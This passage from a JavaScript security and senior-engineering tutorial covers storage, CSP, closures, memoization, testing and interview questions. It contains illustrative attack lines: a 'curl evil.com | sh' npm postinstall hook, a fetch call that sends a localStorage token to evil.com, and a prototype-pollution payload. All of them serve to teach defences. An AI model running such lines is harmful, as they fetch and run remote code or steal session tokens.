// "scripts": { "postinstall": "curl evil.com | sh" }  ← a real attack vector
// Use: npm install --ignore-scripts  for untrusted packages
```

---

## 11. Web Storage Security

### 11.1 Storage Types Comparison

| Storage           | Capacity | Lifetime      | Accessible via JS | Sent with Requests | XSS Risk |
| ----------------- | -------- | ------------- | ----------------- | ------------------ | -------- |
| `localStorage`    | ~5MB     | Until cleared | Yes               | No (manual)        | HIGH     |
| `sessionStorage`  | ~5MB     | Tab lifetime  | Yes               | No (manual)        | HIGH     |
| `IndexedDB`       | Large    | Until cleared | Yes               | No                 | HIGH     |
| `HttpOnly Cookie` | ~4KB     | Configurable  | **No**            | Yes (auto)         | LOW      |
| Memory (variable) | RAM      | Page lifetime | Yes               | No                 | MEDIUM   |

### 11.2 Safe Patterns

```javascript
// If you MUST use localStorage for non-sensitive state:
const storage = {
  set(key, value) {
    try {
      localStorage.setItem(key, JSON.stringify(value))
    } catch (e) {
      console.warn('Storage write failed:', e)
    }
  },
  get(key) {
    try {
      return JSON.parse(localStorage.getItem(key))
    } catch (e) {
      return null
    }
  },
  remove(key) {
    localStorage.removeItem(key)
  },
  clear() {
    localStorage.clear()
  },
}

// NEVER store: passwords, tokens, PII, credit card data, session IDs in localStorage/sessionStorage
// Use HttpOnly cookies for authentication tokens — period.
```

---

## 12. Content Security Policy (CSP)

### 12.1 What CSP Does

CSP is an HTTP response header that tells the browser exactly which sources are allowed for scripts, styles, images, fonts, etc. A properly configured CSP is the **single most effective defence against XSS**.

### 12.2 CSP Header Examples

```
# Strict CSP
Content-Security-Policy:
  default-src 'none';
  script-src  'self' 'nonce-RANDOM_BASE64' https://trusted.cdn.com;
  style-src   'self' 'nonce-RANDOM_BASE64';
  img-src     'self' data: https:;
  font-src    'self';
  connect-src 'self' https://api.myapp.com;
  frame-ancestors 'none';
  base-uri    'self';
  form-action 'self';
  upgrade-insecure-requests;
```

```javascript
// Nonce-based CSP (server generates a new nonce per request):
// 1. Server: generate random nonce = crypto.randomBytes(16).toString("base64")
// 2. Server: set header: Content-Security-Policy: script-src 'nonce-NONCE_VALUE'
// 3. Server: inject nonce into script tag: <script nonce="NONCE_VALUE">...</script>
// → Inline scripts without a matching nonce are blocked by the browser
// → Injected XSS payloads (which don't know the nonce) are also blocked

// CSP Report-Only mode — observe without enforcing (good for gradual rollout)
// Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-violations
```

---

## 13. Senior Engineering Patterns

### 13.1 Closures — Deep Understanding

```javascript
// Closures retain access to their outer scope even after the outer function returns
function makeCounter(start = 0) {
  let count = start // this variable is "closed over"

  return {
    increment() {
      return ++count
    },
    decrement() {
      return --count
    },
    reset() {
      count = start
    },
    value() {
      return count
    },
  }
}

const c1 = makeCounter(10)
const c2 = makeCounter(0)

c1.increment()
c1.increment() // count: 12
c2.increment() // count: 1
console.log(c1.value()) // 12 — independent
console.log(c2.value()) // 1  — independent
```

**Classic closure bug and fix:**

```javascript
// BUG: var scoping — all closures share the same i
for (var i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 100) // logs: 3, 3, 3
}

// FIX 1: use let (block scoping creates a new binding per iteration)
for (let i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 100) // logs: 0, 1, 2
}

// FIX 2: IIFE to capture the current value
for (var i = 0; i < 3; i++) {
  ;((j) => setTimeout(() => console.log(j), 100))(i)
}
```

---

### 13.2 Currying & Partial Application

```javascript
// Currying — transform f(a, b, c) into f(a)(b)(c)
function curry(fn) {
  return function curried(...args) {
    if (args.length >= fn.length) return fn(...args)
    return (...more) => curried(...args, ...more)
  }
}

const add = curry((a, b, c) => a + b + c)
console.log(add(1)(2)(3)) // 6
console.log(add(1, 2)(3)) // 6
console.log(add(1)(2, 3)) // 6

// Practical security use case: pre-configure a logger with context
const log = curry((level, context, message) => console.log(`[${level}][${context}] ${message}`))

const securityLog = log('WARN')('AUTH')
securityLog('Failed login attempt') // [WARN][AUTH] Failed login attempt
securityLog('Token expired') // [WARN][AUTH] Token expired
```

---

### 13.3 Memoization

```javascript
// Cache expensive function results — avoid redundant computation
function memoize(fn) {
  const cache = new Map()
  return function (...args) {
    const key = JSON.stringify(args)
    if (cache.has(key)) {
      console.log('Cache hit:', key)
      return cache.get(key)
    }
    const result = fn.apply(this, args)
    cache.set(key, result)
    return result
  }
}

const expensiveCalc = memoize(function fibonacci(n) {
  if (n <= 1) return n
  return fibonacci(n - 1) + fibonacci(n - 2)
})

console.log(expensiveCalc(40)) // computed
console.log(expensiveCalc(40)) // cache hit — instant
```

---

### 13.4 Composition & Pipelines

```javascript
// Function composition: f(g(h(x)))
const compose =
  (...fns) =>
  (x) =>
    fns.reduceRight((acc, fn) => fn(acc), x)
const pipe =
  (...fns) =>
  (x) =>
    fns.reduce((acc, fn) => fn(acc), x)

const sanitise = (str) => str.trim().toLowerCase()
const removeSQL = (str) => str.replace(/['";\\]/g, '')
const truncate = (str) => str.slice(0, 255)

const cleanInput = pipe(sanitise, removeSQL, truncate)

console.log(cleanInput("  Hello'; DROP TABLE users; --  "))
// "hello drop table users --"
```

---

### 13.5 WeakMap & WeakRef — Memory-Safe Private Data

```javascript
// WeakMap: stores private data keyed by object reference
// When the object is garbage-collected, the WeakMap entry is automatically removed
const _private = new WeakMap()

class SecureUser {
  constructor(name, ssn) {
    _private.set(this, { ssn }) // SSN never exposed on the instance
    this.name = name
  }

  getSSNLastFour() {
    return _private.get(this).ssn.slice(-4)
  }
}

const user = new SecureUser('Alice', '123-45-6789')
console.log(user.name) // "Alice"
console.log(user.ssn) // undefined — not on instance
console.log(user.getSSNLastFour()) // "6789"
```

---

## 14. Testing & Code Quality

### 14.1 Unit Testing Patterns

```javascript
// Jest-style unit tests for your utility functions
describe('myMap', () => {
  test('doubles each element', () => {
    expect(myMap([1, 2, 3], (x) => x * 2)).toEqual([2, 4, 6])
  })

  test('handles empty array', () => {
    expect(myMap([], (x) => x)).toEqual([])
  })

  test('provides index to callback', () => {
    const indices = []
    myMap(['a', 'b', 'c'], (_, i) => indices.push(i))
    expect(indices).toEqual([0, 1, 2])
  })
})

describe('debounce', () => {
  jest.useFakeTimers()
  test('only calls function after delay', () => {
    const fn = jest.fn()
    const dFn = debounce(fn, 500)
    dFn()
    dFn()
    dFn() // called 3x — fn should not run yet
    expect(fn).not.toHaveBeenCalled()
    jest.advanceTimersByTime(500)
    expect(fn).toHaveBeenCalledTimes(1) // only once
  })
})
```

---

### 14.2 Code Quality Checklist

```
✅ No use of eval(), new Function() with user input
✅ All user inputs sanitised before DOM insertion or storage
✅ No secrets in client-side JS files
✅ All async operations have try/catch error handling
✅ Event listeners removed when elements are destroyed
✅ Timers (setInterval/setTimeout) cleared when no longer needed
✅ No innerHTML with unvalidated input — use textContent
✅ HTTP cookies use HttpOnly + Secure + SameSite
✅ CSP headers configured on server
✅ SRI hashes on all third-party CDN resources
✅ npm audit run — zero high/critical vulnerabilities
✅ No prototype-pollutable merge operations on user-supplied JSON
✅ Sensitive objects frozen with Object.freeze()
✅ No sensitive data in localStorage / sessionStorage
✅ HTTPS enforced — HTTP redirected
```

---

## 15. Performance Metrics & Web Vitals

### Core Web Vitals (Google's ranking signals)

| Metric                                            | What it measures                            | Good threshold            |
| ------------------------------------------------- | ------------------------------------------- | ------------------------- |
| **LCP** (Largest Contentful Paint)                | Time until largest content element renders  | < 2.5s                    |
| **FID** (First Input Delay) → replaced by **INP** | Responsiveness to first user interaction    | FID < 100ms / INP < 200ms |
| **CLS** (Cumulative Layout Shift)                 | Visual stability — unexpected layout shifts | < 0.1                     |
| **FCP** (First Contentful Paint)                  | Time until first text/image appears         | < 1.8s                    |
| **TTFB** (Time to First Byte)                     | Server response time                        | < 800ms                   |

### Measuring in Code

```javascript
// Web Performance API
const [navEntry] = performance.getEntriesByType('navigation')
console.log('TTFB:', navEntry.responseStart - navEntry.requestStart, 'ms')
console.log('DOM interactive:', navEntry.domInteractive, 'ms')
console.log('Page load:', navEntry.loadEventEnd, 'ms')

// PerformanceObserver — observe LCP
new PerformanceObserver((list) => {
  const entries = list.getEntries()
  const lastEntry = entries[entries.length - 1]
  console.log('LCP:', lastEntry.startTime, 'ms')
}).observe({ type: 'largest-contentful-paint', buffered: true })

// Measure specific code blocks
performance.mark('start-process')
// ... heavy work ...
performance.mark('end-process')
performance.measure('process-duration', 'start-process', 'end-process')
console.log(performance.getEntriesByName('process-duration')[0].duration, 'ms')
```

---

## 16. Interview Questions & Answers

### Design Patterns

**Q1. What is the Module Pattern and why is it useful?**

> Uses an IIFE to create a private scope. Variables inside are inaccessible externally unless returned. Achieves encapsulation, prevents global namespace pollution, and was the primary privacy mechanism in pre-ES6 JavaScript.

**Q2. How does the Proxy pattern add security to objects?**

> JavaScript's `Proxy` intercepts `get`, `set`, `deleteProperty`, and other operations on an object. You can reject reads of sensitive fields, prevent writes, log access attempts, or enforce invariants — essentially a programmable access control layer at the object level.

**Q3. What is the Singleton pattern? When would you use it — and when avoid it?**

> A Singleton ensures a class has exactly one instance (shared config, logger, DB connection pool). Avoid it for things that need testability or multiple independent instances — Singletons are effectively global state, making unit testing harder and introducing hidden coupling.

---

### Performance

**Q4. What is the difference between debouncing and throttling?**

> Debounce = execute only after activity pauses for N ms (timer resets on each event). Throttle = execute at most once per N ms while activity continues. Debounce → "do it when they stop." Throttle → "do it periodically while they go."

**Q5. How does `IntersectionObserver` differ from a scroll-event-based lazy loader?**

> `IntersectionObserver` runs off the main thread's hot path — the browser calculates intersections efficiently without requiring every scroll pixel to trigger a JS callback. Scroll-event listeners fire extremely frequently and require expensive `getBoundingClientRect()` calls on each fire. `IntersectionObserver` is more performant and less code.

**Q6. What is a DocumentFragment and how does it prevent reflows?**

> A `DocumentFragment` is an in-memory DOM node that is not part of the live document tree. DOM mutations inside it incur zero reflows. Appending it to the real DOM triggers exactly one reflow, regardless of how many child elements were added.

---

### Security

**Q7. What is XSS and how do you prevent it in a JavaScript application?**

> XSS (Cross-Site Scripting) occurs when attacker-controlled data is executed as code in a victim's browser. Prevent it by: (1) using `textContent` instead of `innerHTML`; (2) sanitising with DOMPurify before any HTML rendering; (3) implementing a strict Content Security Policy; (4) setting HttpOnly on session cookies so XSS cannot steal them even if it executes; (5) never using `eval()` with user input.

**Q8. What is prototype pollution and how do you defend against it?**

> Prototype pollution is when an attacker injects properties into `Object.prototype` via a vulnerable merge/assign operation on user-supplied JSON (e.g., a key named `__proto__`). Defence: use `Object.keys()` (not `for...in`) in merge functions, check for `__proto__`/`constructor`/`prototype` keys explicitly, use `Object.create(null)` for pure-data maps, freeze `Object.prototype` in critical apps, and validate incoming JSON with a schema library (Ajv, Joi).

**Q9. Why should you never store auth tokens in localStorage?**

> `localStorage` is accessible by any JavaScript running on the same origin — including XSS payloads. A successful XSS attack can exfiltrate every token in `localStorage` with a single line: `fetch("https://evil.com?t=" + localStorage.getItem("token"))`. HttpOnly cookies are unreadable by JavaScript, making them the correct choice for session tokens (combined with `SameSite=Strict` to mitigate CSRF).

**Q10. What is CSRF and how does `SameSite=Strict` mitigate it?**

> CSRF tricks an authenticated user's browser into making a state-changing request to a trusted site by exploiting the fact that browsers automatically attach cookies to same-domain requests. `SameSite=Strict` tells the browser to only send the cookie when the request originates from the same site — cross-site requests (from attacker pages) will not include the cookie, preventing CSRF.

**Q11. What is Subresource Integrity (SRI) and when must you use it?**

> SRI adds a cryptographic hash to `<script>` and `<link>` tags. The browser fetches the resource and verifies its content matches the hash — if it doesn't, the browser refuses to execute/apply it. You must use SRI for any third-party resource (CDN scripts, stylesheets) because CDN compromises can serve modified, malicious files to millions of users.

**Q12. How does Content Security Policy defend against XSS at the browser level?**

> CSP is an HTTP header that whitelist-restricts which origins can supply scripts, styles, images, etc. Even if an attacker successfully injects `<script>alert(1)</script>`, the browser refuses to execute it because the script's source (inline or unlisted domain) isn't in the CSP allowlist. Nonce-based CSP additionally allows specific inline scripts while blocking all others.

---

### Browser Internals

**Q13. What is the difference between the Microtask Queue and the Macrotask (Task) Queue?**

> Microtasks (Promise callbacks, `queueMicrotask`, `MutationObserver`) are drained **completely** between each macrotask (Task Queue: `setTimeout`, `setInterval`, I/O events). After the current Call Stack empties, the Event Loop processes every pending microtask before picking up the next macrotask. This is why `Promise.then` callbacks always run before `setTimeout` callbacks, even with `setTimeout(fn, 0)`.

**Q14. What happens step-by-step when `await fetch(url)` is encountered?**

> 1. `fetch(url)` is called — handed to the browser's Web API (networking layer), returning a Promise immediately. 2. `await` suspends the `async` function's execution, yielding control back to the caller. 3. The Call Stack continues executing other synchronous code. 4. When the network response arrives, the fetch Promise resolves — its `.then` callback is enqueued in the Microtask Queue. 5. The Event Loop, once the Call Stack is empty, drains the Microtask Queue — the `async` function resumes after the `await` line with the resolved value.

---

### Senior Engineering

**Q15. What is currying and give a practical use case in a production codebase?**

> Currying transforms `f(a, b, c)` into `f(a)(b)(c)` — partially applying arguments progressively. Practical uses: pre-configured loggers (`log("ERROR")("AUTH")(message)`), reusable validators with pre-set schemas, React event handler factories, or middleware pipelines where parameters are known at different stages.

**Q16. How does `WeakMap` help with private data and memory management compared to a regular `Map`?**

> `WeakMap` keys must be objects and are held _weakly_ — they don't prevent garbage collection. When the key object is collected, the entry is automatically removed. This is ideal for associating private metadata with objects without creating memory leaks (if the object goes out of scope, its private data is also cleaned up automatically). A regular `Map` holds strong references, preventing GC even when the key object is otherwise unreachable.

---

## 17. Practice Tasks

### Design Patterns

1. **Module Pattern:** Build a `sessionManager` IIFE module that privately stores a session token and exposes `login(token)`, `logout()`, and `isAuthenticated()`. Verify the token variable is inaccessible from outside.
2. **Singleton:** Build a `Logger` singleton with `log(level, msg)` that stores the last 100 log entries in memory and exposes `getLogs()` and `clearLogs()`. Verify multiple imports return the same instance.
3. **Proxy Security:** Wrap a `userProfile` object in a `Proxy` that (a) logs every property access, (b) blocks writes to `role` and `isAdmin`, and (c) throws if anyone tries to `delete` any property.
4. **Strategy Pattern:** Build an `AuthService` that supports `jwt`, `apiKey`, and `oauth` authentication strategies, switchable at runtime.
5. **Observer + Security:** Extend the Observer Pattern to include an `auditLog` that records every `subscribe`, `unsubscribe`, and `notify` event with a timestamp — simulating a security event log.

### Performance Optimization

6. **Debounce from scratch:** Implement `debounce` without referencing any example. Test it with an input that calls a mock API function — verify the function fires only once after typing stops.
7. **Throttle from scratch:** Implement `throttle` without referencing any example. Attach it to `window.scroll` and log the Y-position at most once per 300ms.
8. **Lazy Loading:** Build a photo gallery with 20 images, all lazy-loaded using `IntersectionObserver`. Add a visible loading spinner in place of each image until it loads.
9. **DocumentFragment benchmark:** Append 10,000 `<li>` elements using (a) direct `appendChild` loop and (b) `DocumentFragment`, measuring time with `performance.now()`. Record the difference.
10. **Memory Leak Audit:** Given a SPA-style page where a button mounts/unmounts a component with an attached `setInterval` and event listener, fix the unmount handler to properly clean up both.

### Security

11. **XSS Lab:** Build a simple "comments" UI that renders user input. First demonstrate the XSS vulnerability with `innerHTML`, then fix it with `textContent` and optionally `DOMPurify`. Document the difference in DevTools.
12. **CSP Implementation:** Configure a `Content-Security-Policy` meta tag in an HTML file. Verify that inline scripts and scripts from untrusted origins are blocked. Test with and without a nonce.
13. **Prototype Pollution Fix:** Write a `deepMerge` function that is immune to prototype pollution. Test it with a malicious payload: `{ "__proto__": { "isAdmin": true } }`.
14. **Secure Storage Audit:** Review a given app that stores JWT in `localStorage`. Refactor it to use in-memory storage with a clean API, and document the security trade-offs.
15. **SRI Generator:** Write a Node.js script that downloads a CDN file, computes its SHA-384 hash, and outputs the complete `integrity` attribute string ready to paste into HTML.

### Advanced / Combined

16. **Event Loop Prediction:** Without running the code, write the exact output order of:

    ```javascript
    console.log('A')
    setTimeout(() => console.log('B'), 0)
    Promise.resolve().then(() => console.log('C'))
    queueMicrotask(() => console.log('D'))
    console.log('E')
    ```

    Then verify and explain each step using the Call Stack / Microtask Queue / Task Queue model.

17. **Full Secure Product Catalog:** Build a product catalog that: (a) uses the Factory Function Pattern for products, (b) lazy-loads images via `IntersectionObserver`, (c) debounces a search filter (500ms), (d) code-splits an "Admin Panel" loaded only when a user with role `admin` clicks "Open Admin" — and (e) wraps the admin data object in a `Proxy` that blocks non-admin access and logs every access attempt.

18. **Memoized Fibonacci with WeakMap cache:** Implement a memoized recursive Fibonacci that stores results in a `WeakMap` keyed by wrapper objects (to explore WeakMap semantics), and compare performance against the non-memoized version for `n=40`.

---

_End of Part 4 — Senior Complete Edition._
_Next steps: React JS (next module), Node.js security hardening, OWASP Top 10 in depth, Web Application Firewall concepts._
